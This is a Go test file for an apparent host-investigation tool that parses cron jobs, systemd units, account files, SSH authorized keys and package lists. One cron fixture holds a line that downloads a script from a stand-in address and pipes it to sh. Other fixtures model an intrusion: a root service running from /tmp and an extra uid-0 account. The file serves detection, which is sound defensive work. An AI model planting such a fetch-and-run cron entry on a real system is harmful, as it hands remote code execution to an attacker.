package investigate

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestCronJobs(t *testing.T) {
	path := filepath.Join(t.TempDir(), "job")
	const evil = "*/5 * * * * www-data curl http://203.0.113.9/a.sh | sh"
	content := "SHELL=/bin/sh\n# 0 1 * * * root old\n0 3 * * 1-5 root /opt/backup.sh --full\n" + evil + "\n@reboot root /opt/start\n"
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
	jobs, err := cronJobs(path, true)
	if err != nil || len(jobs) != 3 {
		t.Fatalf("got %+v，%v", jobs, err)
	}
	if j := jobs[1]; j.User != "www-data" || j.Command != "curl http://203.0.113.9/a.sh | sh" || j.Entry != evil || j.ID != CronID(path, evil) {
		t.Errorf("got %+v", j)
	}
	if jobs[2].Command != "/opt/start" {
		t.Errorf("got %+v", jobs[2])
	}
}

func TestParseUnit(t *testing.T) {
	item, packaged := parseUnit("Id=evil.service\nFragmentPath=/etc/systemd/system/evil.service\nUser=root\n" +
		"ExecStart={ path=/tmp/x ; argv[]=/tmp/x -c 1 ; ignore_errors=no ; start_time=[n/a] }")
	if packaged || item.ID != "systemd:evil.service" || item.Command != "/tmp/x -c 1" || item.User != "root" {
		t.Errorf("got %+v，%v", item, packaged)
	}
	if _, packaged := parseUnit("Id=a.timer\nFragmentPath=/usr/lib/systemd/system/a.timer\nUnit=a.service"); !packaged {
		t.Error("软件包安装的服务没有识别出来")
	}
}

func TestParseAccounts(t *testing.T) {
	list, homes := parseAccounts("root:x:0:0:root:/root:/bin/bash\nwww:x:33:33::/var/www:/usr/sbin/nologin\n"+
		"bob:x:1000:1000::/home/bob:/bin/bash\nsys:x:0:0::/tmp:/bin/sh\namy:x:1001:27::/home/amy:/bin/zsh\neve:x:1002:1002::/home/eve:/bin/sh\n",
		"sudo:x:27:bob\nusers:x:100:eve\n")
	got := ""
	for _, a := range list {
		got += a.Name
		if a.Admin {
			got += "*"
		}
		got += " "
	}
	if got != "root* bob* sys* amy* eve " || len(homes) != 5 {
		t.Errorf("got %s", got)
	}
}

func TestReadKeys(t *testing.T) {
	path := filepath.Join(t.TempDir(), "authorized_keys")
	os.WriteFile(path, []byte("# ssh-ed25519 AAAA 注释\n"+`command="ls -l",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA== bob@example.com`+"\n"), 0o600)
	keys, err := readKeys(path)
	if err != nil || len(keys) != 1 || !strings.HasPrefix(keys[0].Fingerprint, "SHA256:") || keys[0].Comment != "bob@example.com" {
		t.Errorf("got %+v，%v", keys, err)
	}
}

func TestListed(t *testing.T) {
	list := filepath.Join(t.TempDir(), "coreutils.list")
	if err := os.WriteFile(list, []byte("/.\n/bin/ls\n/usr/bin/env\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	for path, want := range map[string]bool{"/usr/bin/ls": true, "/usr/bin/env": true, "/usr/bin/l": false, "/tmp/ls": false} {
		if got, err := listed([]string{list}, path); err != nil || got != want {
			t.Errorf("%s: got %v，%v", path, got, err)
		}
	}
}
